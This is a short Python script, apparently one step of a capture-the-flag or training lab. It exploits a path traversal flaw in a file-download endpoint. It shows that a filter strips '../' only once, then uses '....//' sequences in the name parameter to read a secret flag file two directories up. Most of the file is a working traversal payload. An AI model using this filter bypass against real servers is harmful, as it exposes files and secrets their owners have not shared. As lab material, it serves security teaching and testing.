"""18 Path traversal: the filter strips '../' once, so '....//' collapses into '../'."""
import requests
from common import BASE, step, show, find_flag, done

URL = f"{BASE}/files/download"


def dl(name):
    r = requests.get(URL, params={"name": name})
    return r.status_code, r.text.strip()[:120]


step("Normal use")
show("report.txt", dl("report.txt"))
step("Plain traversal")
show("../../secret/traversal_flag.txt", dl("../../secret/traversal_flag.txt"))
step("404 even though the file exists two levels up. Hypothesis: '../' is removed once")
step("Test: '..././downloads/report.txt' becomes '../downloads/report.txt' only if that's true")
show("..././downloads/report.txt", dl("..././downloads/report.txt"))
step("'....//' minus one '../' leaves '../'")
code, body = dl("....//....//secret/traversal_flag.txt")
show("....//....//secret/traversal_flag.txt", (code, body))
done(find_flag(body))
